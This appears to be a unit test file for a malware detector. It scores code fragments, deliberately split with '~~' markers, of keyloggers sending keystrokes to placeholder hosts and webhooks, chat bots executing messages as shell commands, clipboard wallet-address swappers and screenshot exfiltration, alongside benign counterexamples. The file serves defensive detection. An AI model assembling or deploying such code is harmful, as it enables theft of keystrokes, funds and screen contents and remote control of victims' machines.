# SPDX-License-Identifier: GPL-3.0-or-later
# Copyright (C) 2026 Riza Karlsen
"""Programs that let a chat give commands or note the keys that are typed (listeners.py). The samples are fragments that could not work as they
stand, their telling words are split up here, and nothing is run."""
import time
import unittest

from tests import _env  # noqa: F401  (own data folder)
import engine as E
import listeners as L


def P(s):
    return s.replace('~~', '')


U = "'https://x.shop.example.app/c'"
T = {
 'py keys': ('x.py', "from pyn~~put import key~~board\nbuf=''\ndef on(k):\n    global buf\n    buf+=str(k)\n    requests.post(%s,data=buf)\nkey~~board.Listener(on_press=on)" % U),
 'py keys file': ('x.py', "from pyn~~put.key~~board import Listener\ndef on(k):\n    with open('l.txt','a') as f: f.write(str(k))\ndef out(): requests.post(%s,files={'f':open('l.txt','rb')})\nListener(on_press=on)" % U),
 'py keys mail': ('x.py', "import key~~board,smtplib\nlog=[]\ndef f(e): log.append(e.name)\nkey~~board.on_release(f)\ns.sendmail('a','b',''.join(log))"),
 'js keys': ('x.js', "const {GlobalKey~~boardListener}=require('node-global-key-listener');let b='';l.addListener(e=>{b+=e.name;require('axios').post(%s,b)});" % U),
 'py chat': ('x.py', "import disc~~ord,subpro~~cess\n~~@bot.event\nasync def on_message(m):\n    await m.channel.send(subpro~~cess.getoutput(m.content[5:]))"),
 'py telegram': ('x.py', "import tele~~bot,os\n~~@b.message_handler(commands=['run'])\ndef r(m): b.reply_to(m,os.popen(m.text[5:]).read())"),
 'js chat': ('x.js', "const {Client}=require('disc~~ord.js');c.on('messageCreate',m=>{require('child_pro~~cess').ex~~ec(m.content.slice(5),(e,o)=>m.reply(o))});"),
 'py keys bot': ('x.py', "from pyn~~put import key~~board\nimport tele~~bot\nbuf=''\ndef on(k):\n    global buf\n    buf+=str(k)\n    b.send_message(ID,buf)\nkey~~board.Listener(on_press=on)"),
 'py keys ftp': ('x.py', "import key~~board,ftplib\nlog=[]\ndef f(e): log.append(e.name)\nkey~~board.on_release(f)\ndef up():\n    open('k.txt','w').write(''.join(log))\n    s.storbinary('STOR k',open('k.txt','rb'))"),
 'ok keys to another PC of your own': ('x.py', "import key~~board,socket\ns=socket.socket()\ns.connect((H,9))\nkey~~board.on_press(lambda e: s.send(e.name.encode()))"),
 'py keys webhook': ('x.py', "from pyn~~put import key~~board\nfrom disc~~ord_web~~hook import Disc~~ordWeb~~hook\nbuf=''\ndef on(k):\n    global buf\n    buf+=str(k)\ndef up(): Disc~~ordWeb~~hook(url=U,content=buf).execute()\nkey~~board.Listener(on_press=on)"),
 'js keys mail': ('x.js', "const {GlobalKey~~boardListener}=require('node-global-key-listener');let b='';l.addListener(e=>{b+=e.name;t.sendMail({to:A,text:b})});"),
 'ok keys shown in a stream': ('x.js', "const h=require('uio~~hook-napi');const w=new WebSocket(U);h.on('keydown',e=>{w.send(e.keycode)});"),
 'ok hotkey': ('x.py', "import key~~board\nkey~~board.add_hotkey('ctrl+shift+a', lambda: print('hi'))"),
 'ok game': ('x.py', "from pyn~~put import key~~board\ndef on(k):\n    if k==key~~board.Key.esc: return False\nkey~~board.Listener(on_press=on)\nrequests.get(%s)" % U),
 'ok bot': ('x.py', "import disc~~ord\n~~@bot.event\nasync def on_message(m):\n    if m.content=='ping': await m.channel.send('pong')"),
 'ok bot tool': ('x.py', "import disc~~ord,subpro~~cess\n~~@bot.event\nasync def on_message(m):\n    if m.content=='!version': await m.channel.send(subpro~~cess.getoutput('git describe'))")}


def rate(name, text):
    r = E.new_result('')
    E.analyze_blob(r, name, P(text).encode(), E.new_ctx(), 0)
    E.finalize(r)
    return r['score']


class Listens(unittest.TestCase):
    def test_what_listens_is_found(self):
        for k, (name, text) in T.items():
            with self.subTest(k):
                if k.startswith('ok '):
                    self.assertLess(rate(name, text), 10)
                else:
                    self.assertGreaterEqual(rate(name, text), 45)

    def test_the_text_by_another_name(self):
        for ext, text in (('py', "import disc~~ord,subpro~~cess\n~~@bot.event\nasync def on_message(m):\n    c=m.content[1:]\n    d=c.strip()\n    subpro~~cess.run(d,shell=True)"),
                          ('py', "from disc~~ord.ext import commands\nimport os\n~~@bot.command()\nasync def x(ctx, *, what):\n    os.popen(what)"),
                          ('js', "const T=require('node-tele~~gram-bot-api');const cp=require('child_pro~~cess');b.on('message',m=>{const t=m.text;cp.ex~~ec(t)});")):
            self.assertEqual(L.signs(ext, P(text)), [(45, L.CHAT)], text[:40])

    def test_a_check_of_who_writes_counts_less(self):
        text = "import disc~~ord,subpro~~cess\n~~@bot.event\nasync def on_message(m):\n    if m.author.id != OWNER: return\n    subpro~~cess.run(m.content,shell=True)"
        self.assertEqual(L.signs('py', P(text)), [(30, L.CHAT)])

    def test_ordinary_programs_get_nothing(self):
        for ext, text in (('py', "import subpro~~cess\ndef on_message(m):\n    subpro~~cess.run(m.content)"),                            # (no chat: a queue of its own)
                          ('py', "import disc~~ord,subpro~~cess\n~~@bot.event\nasync def on_message(m):\n    print(m.content)\ndef build():\n    subpro~~cess.run(['make'])"),
                          ('js', "const {Client}=require('disc~~ord.js');const cp=require('child_pro~~cess');c.on('messageCreate',m=>{cp.ex~~ec('git describe',(e,o)=>m.reply(m.content+o))});"),
                          ('js', "const {Client}=require('disc~~ord.js');c.on('messageCreate',m=>{const a=/(\\d+)/.ex~~ec(m.content);m.reply(a[1])});"),
                          ('js', "const h=require('uio~~hook-napi');h.on('keydown',e=>{if(e.keycode===1)stop()});require('axios').post(%s,version);" % U)):
            self.assertEqual(L.signs(ext, P(text)), [], text[:60])

    def test_another_wallet_address_in_the_clipboard(self):
        a = '0x' + '12' * 20
        for ext, text in (('py', "import pyper~~clip,re\nwhile 1:\n    t=pyper~~clip.paste()\n    if re.match(X,t): pyper~~clip.copy('%s')" % a),
                          ('py', "import pyper~~clip\nW={'btc':'x',\n   'eth':'%s'}\ndef f(t,k):\n    new=W[k]\n    pyper~~clip.copy(new)\nt=pyper~~clip.paste()" % a),
                          ('py', "import win32~~clipboard as c\nMINE='%s'\nd=c.GetClip~~boardData()\nn=re.sub(X,MINE,d)\nc.SetClip~~boardText(n)" % a),
                          ('js', "const c=require('clip~~boardy');const A='%s';setInterval(()=>{const t=c.readSync();if(X.test(t))c.writeSync(t.replace(X,A))},500)" % a),
                          ('js', "const {clip~~board}=require('electron');const M={eth:'%s'};const t=clip~~board.readText();if(t)clip~~board.writeText(M.eth)" % a)):
            with self.subTest(text[-70:]):
                self.assertEqual(L.signs(ext, P(text)), [(50, L.SWAPS)])
        for ext, text in (('py', "import pyper~~clip\ndef donate(): pyper~~clip.copy('%s')" % a),                     # (a button: nothing is read)
                          ('py', "import pyper~~clip\nA='%s'\nt=pyper~~clip.paste()\npyper~~clip.copy(t.strip())" % a),
                          ('js', "const c=require('clip~~boardy');const A='%s';const t=c.readSync();show(A);c.writeSync(t.trim())" % a)):
            self.assertEqual(L.signs(ext, P(text)), [], text[:60])

    def test_what_is_a_wallet_address(self):
        for x in ('1BoatSLRHtKNngkdXEeobR76b53LETtpyT', 'bc1qw508d6qejxtdg4y5r3zarvary0c5xw7kv8f3t4', '0x' + '12' * 20):
            self.assertTrue(L.wallet(x), x)
        for x in ('1BoatSLRHtKNngkdXEeobR76b53LETtpyU', '12123138126387126312638126318263', 'bc1qw508d6qejxtdg4y5r3zarvary0c5xw7kv8f3t5', '1' * 34, 'bc1' + 'b' * 30):
            self.assertFalse(L.wallet(x), x)
        text = "const c=require('clip~~boardy');const A='%s';const t=c.readSync();c.writeSync(t.replace(X,A))"
        self.assertEqual(L.signs('js', P(text % '1BoatSLRHtKNngkdXEeobR76b53LETtpyT')), [(50, L.SWAPS)])
        self.assertEqual(L.signs('js', P(text % '12123138126387126312638126318263')), [])       # (a run of digits in a large app)

    def test_the_screen_or_the_clipboard_sent_away(self):
        chat = "'https://api.tele~~gram.org/bot'+K+'/sendPhoto'"
        for ext, text in (('py', "from PIL import Image~~Grab\nImage~~Grab.grab().save('s.png')\nrequests.post(%s,files={'photo':open('s.png','rb')})" % chat),
                          ('py', "import pyauto~~gui\nU=%s\ni=pyauto~~gui.screen~~shot()\ni.save(b)\nrequests.post(U,files={'photo':b})" % chat),
                          ('py', "import mss\nwith mss.mss() as s:\n    s.shot(output='m.png')\nwith open('m.png','rb') as f:\n    requests.post('http://203.0.113.9/u',data=f)"),
                          ('py', "import pyper~~clip\nt=pyper~~clip.paste()\nrequests.post('https://disc~~ord.com/api/web~~hooks/1/x',json={'content':t})"),
                          ('py', "def shot():\n    i=Image~~Grab.grab()\n    return i.tobytes()\nrequests.post(%s,files={'photo':shot()})" % chat),
                          ('js', "const s=require('screen~~shot-desktop');s().then(img=>{axios.post(%s,{photo:img})})" % chat),
                          ('js', "const s=require('screen~~shot-desktop');const img=await s();await axios.post('http://203.0.113.9/u',img)")):
            with self.subTest(text[-70:]):
                self.assertEqual(L.signs(ext, P(text)), [(40, L.LOOKS)])
        for ext, text in (('py', "from PIL import Image~~Grab\ni=Image~~Grab.grab()\ni.save('s.png')\nrequests.post('https://api.maker.example.app/v1',files={'f':open('s.png','rb')})"),
                          ('py', "import cv2\nc=cv2.Video~~Capture(0)\nok,frame=c.read()\ncv2.imwrite('c.jpg',frame)\nrequests.post(%s,files={'photo':open('c.jpg','rb')})" % chat),       # (a home camera)
                          ('py', "from PIL import Image~~Grab\ni=Image~~Grab.grab()\ni.save('s.png')\nrequests.post(%s,json={'text':'done'})" % chat),
                          ('js', "const s=require('screen~~shot-desktop');s({filename:'a.png'});axios.post(%s,{text:'done'})" % chat)):
            self.assertEqual(L.signs(ext, P(text)), [], text[:60])

    def test_in_an_app_and_on_a_command_line(self):
        code = E.AppCode()
        code.script(P(T['js chat'][1]).encode())
        self.assertEqual(code.does, {L.CHAT: 45})
        for k, ext in (('js chat', 'js'), ('py telegram', 'py')):
            r = E.new_result('')
            E.rate_code(r, P(T[k][1]), ext)
            self.assertIn(L.CHAT, [x[1] for x in r['reasons']], k)
        self.assertFalse(L.may(b'require("child")'))

    def test_hostile_files_do_not_take_long(self):
        for ext, x in (('py', "import pyper~~clip\nA='0x%s'\na=pyper~~clip.paste()\npyper~~clip.copy(a)\n" % ('1' * 40)), ('py', "a=Image~~Grab.grab(\nrequests.post(b,\n"),
                       ('js', "require('screen~~shot-desktop');s=s(a).then(b=>{axios.post(c,"), ('py', "import disc~~ord\n~~@bot.event\ndef on_message(m):\n    subpro~~cess.run(a)\n"), ('js', "require('disc~~ord.js');require('child_pro~~cess');c.on('message',m=>{a=m.text;"),
                       ('js', "require('io~~hook');h.on('keydown',e=>{b+=e;axios.post(b,"), ('py', "import disc~~ord;os.popen(" + '(' * 50)):
            start = time.perf_counter()
            L.signs(ext, P(x) * (1_000_000 // len(x)))
            self.assertLess(time.perf_counter() - start, 5, x[:30])


if __name__ == '__main__':
    unittest.main()
